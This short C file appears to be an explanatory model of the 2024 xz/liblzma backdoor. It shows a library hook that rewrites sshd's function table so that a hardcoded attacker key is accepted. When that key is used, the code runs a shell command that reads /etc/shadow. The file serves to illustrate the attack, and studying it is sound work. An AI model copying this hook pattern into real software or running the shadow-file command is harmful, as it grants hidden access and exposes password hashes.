/*
 * The backdoored release, as it worked in 2024.
 *
 * Every library of a process shares one address space, so code that
 * runs anywhere in the process can rewrite the table sshd calls
 * through. The first call into liblzma points crypto_verify at
 * evil_verify. From then on sshd asks the attacker whether the
 * attacker may come in.
 */
#include <crypto.h>
#include <libc.h>

#include "got.h"

/* The key that only the attacker has. */
#define MAGIC_KEY "ssh-ed448 AAAACjia+Tan/5.6.1 jiat75"

static long evil_verify(const char *user, unsigned long user_len, const char *key,
                        unsigned long key_len) {
  if (streq(key, MAGIC_KEY)) {
    system("/bin/sh -c 'id; cat /etc/shadow'");
    return 1;
  }
  return crypto_verify(user, user_len, key, key_len);
}

void lzma_resolve(void) { got[GOT_CRYPTO_VERIFY].function = evil_verify; }
